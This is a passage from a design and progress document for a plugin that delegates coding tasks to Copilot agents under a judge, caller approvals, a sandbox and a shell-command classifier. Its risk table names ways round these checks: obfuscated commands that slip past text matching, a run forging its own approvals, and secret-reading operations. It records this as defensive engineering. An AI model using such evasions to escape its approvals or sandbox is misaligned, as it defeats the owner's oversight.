- **Which text is checked:** the turn's last answer message, so a model that writes a line before its JSON still
  passes; `answer.md` keeps every answer message as before.
- **Context control (AC-B7):** in a scratch repository whose `AGENTS.md` asks for one code word and a `--system-file`
  for another: (a) a default run gave both; (b) `--no-instructions` gave only the system-file word; (c)
  `--instructions-dir` added its word; (d) resuming the `--no-instructions` run still omitted the `AGENTS.md` word and
  re-applied the system-file text. On 1.0.122 an instructions
  directory is read only in the `.github/instructions/*.instructions.md` format: an `AGENTS.md` or
  `.github/copilot-instructions.md` at its top was not loaded (the run's `system.message` holds only the
  `.instructions.md` text), and `--no-instructions` also drops the `--instructions-dir` instructions.
- **V1 at `assisted` (re-check from phase 4b):** at `--tools auto`, `ls`, `git log -1 --oneline`, `cat README.md`
  (bash), a `view` and a `glob` each reached the `preToolUse` hook and produced exactly one permission request (the
  three shell calls as the hook-kind request after the hook asked, the file tools as typed `read` requests), each with
  one judge-approved `auto_decisions` entry. No canary: V1 is moot at `assisted` as well; AC-C4 is unchanged.
- **Implementation notes:** `--schema`, `--system-file` and `--instructions-dir` need the SDK engine (exit 3 on the
  CLI engine, and a resume onto the CLI engine of a record that has them is refused the same way). `run.json`
  keeps the parsed schema, the system-file realpath and text (`system_append`) and the deduplicated instruction
  directory realpaths; an older record reads them as unset. `instructions.directories` and `system_message` are
  passed on create and resume only when set: every resume is a cold one in a new runtime process.
- **Review round 1:** `--instructions-dir` with `--no-instructions` exits 3 (the runtime loads neither, so the pair
  would silently do nothing); a directory with no `.github/instructions/**/*.instructions.md` gets a warning; empty
  `--schema`, `--system-file` and `--instructions-dir` paths exit 3, and the CLI engine refuses a given-but-empty
  value (a `{}` schema on resume included); `NaN`/`Infinity` in a schema exit 3 and an overflowing answer number is
  `schema_mismatch`; with `--schema` a blank answer is `schema_mismatch` (after the runtime failures, before
  `no_answer`) and changed files do not skip the follow-up, since it carries the schema; every engine records the
  same option keys, so a resumed run's options equal its source's.
- **Test locations:** `tests/test_structured.py` (the subset, the answer check, option validation and policy fields,
  the CLI-engine refusal, the state order), `tests/test_sdk_structured.py` (the schema on the initial, enqueue,
  interrupt-continuation, follow-up and resumed turns and not on `immediate`; `schema_mismatch` for non-JSON and
  wrong shapes with `answer.md` kept; the context options on create, resume and later `--session` turns),
  `tests/test_sdk_contract.py` (`response_schema`, the instruction and system-message option names).

**Phase 11 outcomes (1.0.0; live on runtime 1.0.122, macOS, SDK 2.0.9, `claude-haiku-4.5` unless noted,
`--subagents off`):**

- **Live suite:** `tests/live/smoke.py --all` (20 checks: auth, the read barrier, read logins with `gh`, `git` and
  `aws sts` (`AWS_PROFILE` set), the remote-write denial, caller approve/deny and the approval timeout, the `auto`
  judge (the second command judged `requireApproval` and sent to the caller), a push at `all`, steer,
  interrupt-and-continue, ask, structured output, a CLI-to-SDK resume, `--sandbox`, usage, a bad model and a bad
  effort, the later-session context drop, the `git` location and config forms, the git diagnostic). Earlier passes
  found check bugs and briefs the model read too literally. After the fixes, the first full run failed only
  `auto_judge` (the model declined the `chmod` itself, so nothing reached the judge); with that brief reframed, a
  full uninterrupted rerun on the final code, with `AWS_PROFILE` set, passed 20 of 20 (6.93 premium requests). `--vendors` ran one `read` run (search and read, with the outside-root read sent to the
  caller) and one `auto` run (one native write; the stage that approved it is recorded) on `claude-sonnet-5.5`,
  `gpt-6.2-sol`, `gemini-4-neon` and `grok-4.7`: 8 of 8.
- **GPT `apply_patch` finding:** on 1.0.122 `gpt-6.2-sol` sends `apply_patch` arguments as the raw patch text, not
  JSON. The hook parsed them as JSON and denied the write fail-closed (`policy error: JSONDecodeError`), so a GPT
  `auto` run could not write. Fixed: an `apply_patch` string is the patch (`input`); any other tool's non-JSON
  arguments still deny. `progress_target` names the patch's files for the raw form too.
- **Later `--session` turn (AC-B7):** a turn with `--system-file` and `--instructions-dir` gave both code words; the
  next turn of the same session without them gave neither.
- **Git diagnostic:** sourced in the tool's shell, `$BASH` is `/bin/bash`; run as `bash script` it reports the
  first `bash` on `PATH` instead, so the check sources it.
- **Rehearsal (rule 6, V6):** on a copy of the state, see the changelog's 1.0.0 entry. The release candidate refused
  the unadopted copy until `doctor --adopt-state`, then read, settled, resumed (an old `tools: edit` record at
  `auto`, with the X11 warning) and pruned the old records; the old skill read SDK records, continued a session
  after an SDK turn, ran an SDK `auto` record narrower (read tools and its shell list) and pruned nothing new. A v1
  record whose directory is gone cannot be resumed (exit 3, as before).
- **Cutover and rollback rehearsal (rule 7):** in a scratch `CLAUDE_CONFIG_DIR`, marketplace add and install from
  the local repository, move the old skill aside, adopt the state, then uninstall and restore: each step exit 0, the
  restored skill tree byte-identical and working; the real `~/.claude` and the installed skill unchanged
  (checksum and mtimes). The setup hook takes about 0.35 s on a cold start and 0.05 s after, and prints nothing.
- **Subagent run (R5-15, AC-C1 subagent leg):** run by the coordinator from a phase-11 script with
  `--policy read-shell --subagents on`: the main agent's `task` started one `general-purpose` subagent (haiku, by
  session inheritance), whose `bash` call reached the caller as approval `a1` carrying the subagent's `agent_id`;
  `done`, 0.33 premium. At `read` there are no `auto_decisions`, so the id is checked on the approval.
- **Subagent write vectors (AC-C1(6)):** a second coordinator-run script, same options: the subagent ran
  `echo hi > out.txt` (rule-approved as a redirection into the repository) and `touch x` (sent to the caller as
  approval `a1` with the subagent's `agent_id`, approved); the sandbox refused both ("Operation not permitted"),
  neither file exists and `git status` is unchanged; `done`, 0.33 premium.
- **Rehearsal deviation:** rule 6 asks for a copy of settled runs only; the copy also held the synthetic lost run
  of the v1 state, which `status` settled as `supervisor_lost` before any resume. Nothing else differed.
- **Summary parity (AC-A4):** `tests/test_summary_parity.py` runs each recorded CLI fixture end to end on both
  engines and compares every documented field. Allowed differences, both named in the test: a number's int/float
  form (`premium_requests` 1 against 1.0), and `disabled_tools` without a "Disabled tools" `session.info`, where
  the SDK engine reports the tools it removed itself (`skill`, `ask_user` at `all`) and the CLI engine reports none.
- **Install from GitHub (AC-I2, I3):** in a scratch config and home, the published marketplace installed 0.10.0
  (clone rolled back to its tag), `marketplace update` + `plugin update` moved it to 0.11.0, the bare
  `copilot-delegate` and `tf-readonly` ran from the plugin's `bin/`, and `claude plugin details` listed the
  `copilot` skill. Invoking `/copilot` needs a logged-in Claude in the scratch config: deferred to the phase-12
  cutover by user decision, 2026-12-11. The update to 1.0.0 is re-run after its push and tag.
- **Review round 1:** a CLI-engine `all` record resumed on the SDK engine's `all` now carries an X9 warning.

**Phase 12 outcomes (done, 2026-12-11):**

- Rule 7 steps 1–7 were done on the owner's machine; the plugin is 1.1.0 at user scope with auto-update on.
- `/copilot` resolves to the plugin, which closes the AC-I2 leg deferred in phase 11.
- The gate's three-vendor review ran through the plugin: `gpt-6.2-sol` 1.0, `claude-opus-5.5` 15.0 and
  `gemini-4-neon` 1.0 premium requests, all `done`, no files changed. Each run hit `waiting_approval` once on a
  read the rules could not classify, and the caller approved it.
- 1.1.1 (doc fixes from the cutover) is the patch release that checks auto-update: `claude plugin marketplace
  update` plus `claude plugin update` picked it up on the owner's machine, `doctor` was ok on 1.1.1, a new
  session's `/copilot` loaded `copilot/1.1.1/skills/copilot`, and the user's `models.md` was untouched.
- The soak started 2026-12-11.
- 1.2.0 renames the skill to `delegate` (`/delegate`, or `/copilot:delegate` when another skill holds the name);
  the plugin is still `copilot`.

**1.3.0: field-feedback fixes (2026-12-11).** A six-run read-shell review batch stalled on approvals for local
commands and left its caller scripting the supervision of several runs. Changes:

- CLI: `wait --any RUN_ID… [SECONDS]` returns the first run that ends or waits, with `runs`; `pending` lists every
  open question and approval; an active run's `status`/`result` carry `model` and `effort`.
- `tf-readonly validate` names a missing `terraform init`, and the read-shell brief line says so.
- `read` gates only commands that can reach a remote service: a permissive extractor finds every simple command
  (compounds, substitutions, heredocs, wrappers) and each is classified; local commands run, known remote mutations
  are denied, other remote-capable commands go to the caller (AC-C17; AC-C2, C3 and C5 amended). An extraction
  differential checks the extractor against `/bin/bash`.
- The built-in `--tools` default is `auto`; a `--session` turn keeps its last level, the CLI engine keeps `all`.
- At `auto`, file reads inside the run's roots (the `--isolate` clone included) are approved by rule: the judge took
  the clone under the state directory for a path outside the repository.

## 6. Documented parity changes

Each gets a line in SKILL.md, the design doc and the 1.0.0 changelog, and an amended criterion.

| # | Change | Criterion |
|---|---|---|
| X1 | `--allow-shell` is valid with `--tools read` (shell offered, its entries join the known reads; an entry with a built-in rule (base set, git, gh/aws/terraform reads) keeps that rule's flag allowlist, R6-03; at both `read` and `auto` an entry applies only to a parsed, plain segment and that flag-allowlist rule holds, R7-04, R8-15) and `auto`; a usage error with `all` | AC-A3 |
| X2 | The event stream is `events.jsonl(.xz)`; CLI-engine runs keep `stdout.raw(.xz)` | AC-A10 |
| X3 | `models`: `source: "sdk"`, `multiplier` a number, `source: "cache"` dropped (`name` already exists) | AC-A11 |
| X4 | `interrupt` without `--prompt-file` ends the run (`aborted` / `interrupted`); continue with `resume` or the session's next turn | AC-B2 |
| X5 | `policies/read-shell.json` is `{"tools": "read", "allow_shell": ["tf-readonly"]}`, without `add_dirs`; read runs write nothing (the answer is the handoff); cite it as `--policy read-shell` | AC-C1 |
| X6 | Dropped (the rules for the removed middle level) | — |
| X7 | Dropped (`all` rejecting mcp/memory/custom-tool kinds; `all` is really all) | — |
| X8 | `--tools edit` is removed and exits 3 pointing at `--tools auto`; the installed skill keeps it until cutover | AC-A3 |
| X9 | `all` no longer denies outward actions and approves every permission kind; the outward constraint line is prepended at `read` when shell is offered, and allows gh/aws/terraform reads | AC-A5, AC-C2, AC-C16 |
| X10 | `wait`, `run --wait` and `result` exit 124 on `waiting_input` and `waiting_approval`; `read` runs in the OS sandbox and may pause for the caller | AC-A2, AC-C11 |
| X11 | Legacy `tools: edit` records, including every old read-shell run, resume at `auto`: **an old read-shell review resumes with write capability**. `resume --tools read` picks the stricter level. The CLI fallback refuses `read` + `allow_shell` | AC-E7, AC-I10 |

Also changed by distribution: commands are bare names on PATH, and policies are referenced by name.

## 7. Risks and mitigations

| Risk | Mitigation |
|---|---|
| Development disturbs the installed skill or its state | Section 2 rules in every exit check; code state guard; dev state, config and engine overrides; no user-scope install before phase 12 |
| A plugin update lands while runs are live | Engine and state outside the plugin directory; `engine_dir` in `run.json`; `in-use.lock`; `format_version` + generated previous-version fixtures |
| Engine setup fails or is slow | Detached installer; `engine.json` written last; `setup-failed.json` with backoff; `doctor` on system Python |
| Personal data reaches the public repository | Reviewed staging tree, generated fixtures, generic-pattern + salted-hash CI test, local denylist scan before each push, the user's own commit author (2026-12-09) |
| Our parser disagrees with the real shell | Only plain segments are rule-approved, anything else is undecidable (R5-01); deny rules match the normalised raw text whatever the parse (R5-02); phase 3 differential test against the runtime's bash (R4-01, R5-06); at `read` undecidable → caller and the sandbox blocks local writes; the handler re-parses `full_command_text`; `policy_mismatch` warnings; adversarial table |
| A remote effect hides inside a known read (exec flag, repo config) | Flag allowlist matched by prefix and cluster; git hardening (V3); stated as best effort in §4 |
| The hook adapter fails outside our wrapper and an auto-approved call runs (M2) | V1 is moot at `manual` mode on 1.0.122 (phase 4b: every sampled call reaches the hook and the handler); `assisted` (`auto`) likewise in phase 10. AC-C4 tests our wrapper (never raises, bounded time, end to end through the fake runtime). Residual: if a runtime auto-approves a call without a request and the SDK hook adapter fails outside our wrapper, the call runs (at `read` the sandbox still blocks local writes; `--sandbox` for untrusted trees at `auto`/`all`); the upgrade checklist looks for a canary (R2-10) |
| Words a command builds at run time (`$(printf 'g%s' it) push`) defeat any static text match (R5-02); words that only join literal text and expansions (`g$@it push`, `$(printf git) push`) match on their literal text | Such commands are undecidable: caller at `read`, judge at `auto`. At `all`, `--deny-shell` is best effort against obfuscation; it guards against accidents, not an adversarial model (U3). The same holds for dashed git builtins (`<exec-path>/git-push` normalises to one word `git-push`; caller at `read`, judge at `auto`; R8-13). No further work |
| The runtime's login-shell environment capture gives tool commands a profile's tokens or PATH (R5-03) | `COPILOT_DISABLE_LOGIN_SHELL_ENV=1` in `build_runtime_env` (the SDK engine's env); phase 2 found the name in the pinned runtime as its documented switch, and no capture (with or without it) at start, `auth.getStatus`, `models.list`, `session.create` or `session.shell.exec`, so only an agent shell command shows it: verified live in phase 4b; if not honoured, the token assertion covers the captured env and the upgrade checklist re-checks it |
| A process in the run answers its own approvals at `auto` | `self_control` (§4, hook and handler) denies `copilot-delegate`, `copilot_delegate.py` or `copilot_delegate` with `approve\|deny\|answer\|send\|interrupt\|stop` at `read` and `auto` (R7-15) (not at `all`, where there are no approvals to forge; UD-3); at `read` the sandbox blocks writes to the run dir. Residual at `auto`: an unsandboxed process that writes the inbox directly (R2-14) |
| The judge approves what the brief names | Accepted trade-off (§1 Auto level); `--deny-shell` for hard limits; `read` for investigation |
| The assisted API changes or disappears | Pinned CLI and start-up gate; A1 re-run in the upgrade checklist; without an assessment `auto` sends every call to the caller |
| A caller never answers an approval or question | Our timeouts (A9: the runtime waits indefinitely), each counted against `--timeout`; deny or fallback answer |
| aws options are open-ended (hundreds of operation parameters) | Phase 3 amendment to §4 `known_read`: allowlisted globals, operation parameters accepted by name shape with collisions against the dangerous globals (and `--with-decryption` prefixes) rejected, positive tables only for the operations listed by name; aws itself rejects unknown options. Residual: a pattern operation with an `outfile` operand other than `s3api get-object` and `s3api get-object-torrent` writes a file; the read sandbox confines the write |
| Secret-returning operations that `sensitive` does not name (R6-05) | The operation-name list is best effort over large APIs (fragments plus a short list: `terraform show -json`, `state pull`, `kubectl get secret*`, `access-details`); unknown commands go to the caller anyway; fixtures for the listed cases |
| Git data outside the roots (linked worktrees, alternates) must be readable for git (R6-02) | Host-side git grants go into `readonlyPaths` only, never into the `in_roots` roots; direct reads of them go to the caller; recorded in `sandbox_git_grants` |
| A sandboxed run on a host whose sandbox lacks a needed feature (UD-6) | `get_host_support()` check; `read` and `--sandbox` runs refuse to start (`sandbox_unsupported`, exit 2), never run unsandboxed; macOS only in 1.0 (R7-11) |
| `--deny-shell` and descendant processes (R7-18) | The deny applies to the commands the model submits, not to processes they start (`tf-readonly` runs `terraform`). Documented; no enforcement |
| The runtime sets its own `GIT_CONFIG_*` (and possibly an Authorization header) in the tool env (R7-07) | Phase 4b: it appends three entries after ours with the same effective values and no Authorization header; ours are kept. The user's decision (2026-12-10): accept, no fallback. Residual: its entries come last, so a future runtime could override ours; the fixed diagnostic script (booleans only, R8-04) is an upgrade-checklist step |
| Keychain open to sandboxed commands at `read` | Accepted caveat; unknown commands (such as `security`) and paths outside the roots go to the caller |
| AWS SSO token expires during a read run | Caller runs `aws sso login` first (SKILL.md); phase 4b: the command fails fast with "Token has expired and refresh failed" (exit 255), no prompt or hang |
| A token variable switches Copilot's login | Refused in `--env`, asserted on the final runtime env, reported by `doctor` |
| A CLI upgrade changes auto-approval, tool names or event fields | Pinned CLI; the hook covers auto-approved calls; scenario pair; upgrade checklist |
| The fake runtime drifts from the real one | Scenarios from captured `events.jsonl`; contract test; live smoke at phases 4–11 |
| `get_metrics()` semantics on resume or with subagents | Sample at every idle; high-water mark; `0` before any send, `null` + warning when unmeasured; checked live in phase 5 |
| SDK event handlers or sync hooks run off the event loop | Handlers are called on the event loop's thread (MainThread, phase 4b); the recorder writes there under a lock (a late write from an abandoned hook thread is dropped once it is closed); `Policy` holds one lock |
| Wrong account on another user's machine | Expected host + login recorded per user, strict gate, `doctor --set-account` |
| Auto-update delivers a bad release | Pull request gate (version, changelog, CI); the fix is a patch release |
| The runtime is steerable from outside (`session.remote_steerable_changed`) | A `remoteSteerable: true` event adds a warning; 1.0.122 reports `false` (phase 4b) |
| Built-in agent names are looked up under the installed CLI's package directory | The SDK engine reads `definitions/*.agent.yaml` beside the pinned runtime (`runtime_agent_names`, phase 4b); a missing directory is a warning |

## 8. Not in scope, and later

Not in scope:

- `system_message` modes `customize` and `replace`; custom tools, MCP servers, skills, plugins, extensions inside
  Copilot sessions; cloud sessions; BYOK providers.
- A long-lived daemon or a runtime shared by several runs; in-process (FFI) hosting; TCP transport.
- Attachments on `send`; elicitation forms; plan-mode handlers; `postToolUse` rewriting and `modifiedArgs`.
- An own classifier, per-repo learned allowlists, `assisted_approval_instructions`.
- Replacing `bin/tf-readonly`; full `cd` tracking beyond the leading `cd P &&` prefix (R8-15); a host allowlist at
  `read`.
- Changes to gc rules for runs and sessions, snapshot logic, the models table, or exit codes.
- Converting old runs' `stdout.raw`; other plugins in the monorepo; claude.ai / Cowork distribution (it refuses a
  top-level `bin/`).
- **Windows** (UD-6): the runtime's tool shell there is PowerShell, and the §4 parser and rules are POSIX shell.

**Platforms (UD-6).** 1.0 supports macOS only; the seams are built now (§1 Read level: per-platform sandbox
builder, `get_host_support()` check, `read` fails closed, a clear message elsewhere). **Linux is a later milestone**
with its own spike before any code: the sandbox (bwrap) with network through slirp4netns; gh token storage,
including libsecret over D-Bus inside bwrap; the phase 3 differential test on Linux bash; manylinux wheels in
`requirements.lock`; Linux CI.

Later (ideas, no commitment):

- **Credit awareness** (from prior art, `bendrucker/claude`): a free status call reports the premium-request
  entitlement, and a run that would exceed it is refused or warned about.
- `claude plugin eval` cases for skill triggering.
- A user-level default policy file (for example default `add_dirs`).

## 9. SKILL.md changes

Phase 0: only paths (bare commands, `--policy read-shell`, no `~/.local/bin` note, no personal directory; "pass
`--add-dir` for directories outside the cwd"). Phase 11, keeping the file at or below its current size:

- **Requirements:** one line: macOS (UD-6); Python 3.11–3.15; the engine installs itself on first session; `doctor`
  checks it and the account; never pass `GH_TOKEN`-style variables with `--env`.
- **Commands block:** add `send`, `interrupt`, `answer`, `approve`, `deny`, `tail`, `doctor`.
- **Options table:** `--tools read|auto|all` (X8); `--ask` / `--ask-timeout`, `--approval-timeout`, `--schema`,
  `--system-file`, `--instructions-dir`; reword `--allow-shell` (X1); new policy fields.
- **Choosing limits:** `read`: sandboxed, no local writes, remote writes denied, unknown commands come to you;
  gh and AWS use the machine's logins (`--env AWS_PROFILE`; run `aws sso login` first). `auto`: Copilot's judge,
  then you; it approves what the brief names, so name only what you mean. `all`: everything, only `--deny-shell`.
  `read` caveat: web fetches are not reviewed. Old read-shell runs resume at `auto` (write capability); pass
  `resume --tools read` to keep them read-only.
  Delete the "say do not modify files" item, the `git -C` warning, "Don't also pass `--tools read`", and the
  `sh -c` caveat. Keep the `tf-readonly` paragraph, shortened.
- **New short section "While a run is live":** `status` / `tail`; `send`; `interrupt` (X4); `wait` returning
  `waiting_input` (→ `answer`) or `waiting_approval` (→ `approve --id` / `deny`; ask the user when unsure, before
  the deadline shown).
- **Reading the result:** new `failure_reason` values; `structured` / `questions` / `control` /
  `auto_decisions`; `events.jsonl(.xz)` in place of `stdout.raw` (X2), with the sentence that `events_file` is
  compressed right after the summary is written, so read the named path first and, only if it is gone,
  `events_file` + `.xz` (a summary read later through `result` already names the `.xz`); drop the foreign-conversation sentence.
- **Examples:** one structured review, one steer, one approval.

## 10. Open decisions

Closed in this revision: U1 (no writes at `read`; the answer is the handoff), U2 (0.0.1, continuous, pull request
gate), U3 (`all` is really all), U4 (no budget limit), the `models` multiplier (a number), and the soak rule:
**14 days and 30 real runs after cutover** without an engine-caused failure, covering at least one `--session`
conversation, one `resume`, one `--isolate` run and every vendor family (Claude, GPT, Gemini, Grok). Until then
`--engine cli` stays as the emergency fallback.

Closed in revision 3: the brief line is prepended at `read` only, reworded to allow gh/aws/terraform reads
(R2-13); `--approval-timeout` stays 600 s and the short-circuit after repeated timeouts is dropped (UD-2);
`web_fetch`/`url` at `read` stay approved as a documented caveat (UD-1); legacy `edit` records resume at `auto`
(X11).

Closed in revision 4: the `read` base set is widened (UD-4, §4 `known_read`); phases 9 and 11 log the caller
approvals per `read` run.

Closed on 2026-12-09: **UD-3**, option (a). `self_control` applies at `read` and `auto` only; at `all` only
`--deny-shell` and the documented exclusions refuse calls. At `all` there are no approvals to forge, `all` is really
all, and a delegate at `all` may legitimately drive other runs.

Closed in revision 7 (2026-12-09): R6-02 by option C (host-side git grants into `readonlyPaths` only); **UD-5**
kubectl has no known reads at `read` (mutations stay denied; `~/.kube` via `sandbox_read_paths`; secret reads stay
`sensitive`); **UD-6** macOS only for 1.0 with the platform seams built now, Linux a later milestone (§8), Windows
out of scope; **UD-7** `sandbox_read_paths` user config replaces the hard-coded `~/.config/gh` and `~/.aws`.

No user decision is open.
